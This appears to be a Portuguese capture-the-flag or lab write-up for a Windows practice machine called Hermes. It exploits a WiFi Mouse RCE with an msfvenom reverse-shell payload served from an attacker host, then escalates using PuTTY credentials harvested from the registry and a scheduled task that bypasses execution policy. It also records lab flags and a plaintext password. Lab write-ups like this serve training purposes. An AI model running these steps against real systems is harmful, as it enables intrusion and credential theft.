# Hermes — 192.168.131.145

## Nmap

```
21/tcp   open  ftp
80/tcp   open  http
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
1978/tcp open  unisql      ← WiFi Mouse (EDB-49601)
3389/tcp open  ms-wbt-server
7680/tcp open  pando-pub
161/udp  open  snmp
```

## Initial Access — EDB-49601 (porta 1978 — WiFi Mouse RCE)

Porta 1978 → WiFi Mouse 1.7.8.5 → exploit 49601.

O exploit original é Python2 — corrigir para Python3: substituir `.decode("hex")` por `bytes.fromhex()` nos três `sendto`.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.167 LPORT=4444 \
  -f exe -o /tmp/payload.exe

python3 -m http.server 8080 -d /tmp/ &
```

Listener Python interativo (nc com redirecionamento não permite envio de comandos):

```python
import socket, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', 4444)); s.listen(1); s.settimeout(25)
conn, addr = s.accept(); conn.settimeout(6)
# enviar comandos via conn.send(b'cmd\r\n')
```

```bash
python3 49601_py3.py 192.168.131.145 192.168.45.167:8080 payload.exe
```

Shell recebida como `oscp\offsec`.

## local.txt

```
ec0d6683a4abf3fc94b0a8f47c1a98d2
```

## Privilege Escalation — Credenciais PuTTY em registro

```
HKCU\Software\SimonTatham\PuTTY\Sessions
  zachary → "&('C:\Program Files\PuTTY\plink.exe') -pw 'Th3R@tC@tch3r' zachary@..."
```

**Credencial:** `zachary / Th3R@tC@tch3r`

Acesso ao proof.txt via scheduled task com credenciais de zachary (admin).

Escrever PS script em `%TEMP%` do usuário offsec (gravável) e criar task que roda como zachary:

```python
# No shell Python interativo com conn ativo:
ps_script = 'Copy-Item C:\\Users\\Administrator\\Desktop\\proof.txt C:\\Users\\Public\\pf.txt; icacls C:\\Users\\Public\\pf.txt /grant Everyone:F'
send(f'powershell -c "\'{ps_script}\' | Out-File C:\\Users\\offsec\\AppData\\Local\\Temp\\gp.ps1 -Encoding ASCII"')
send('schtasks /create /tn GP3 /tr "powershell -ep bypass -f C:\\Users\\offsec\\AppData\\Local\\Temp\\gp.ps1" /sc ONCE /sd 01/01/2000 /st 00:00 /ru zachary /rp Th3R@tC@tch3r /f')
send('schtasks /run /tn GP3')
# aguardar ~6s
send('type C:\\Users\\Public\\pf.txt')
```

> **Nota:** C:\Windows\Temp é restrito para `offsec`. Usar `C:\Users\offsec\AppData\Local\Temp` para o script e `C:\Users\Public\` para o output (world-writable).

## proof.txt

```
ba5cec5ee65c3858203205cc455755e7
```
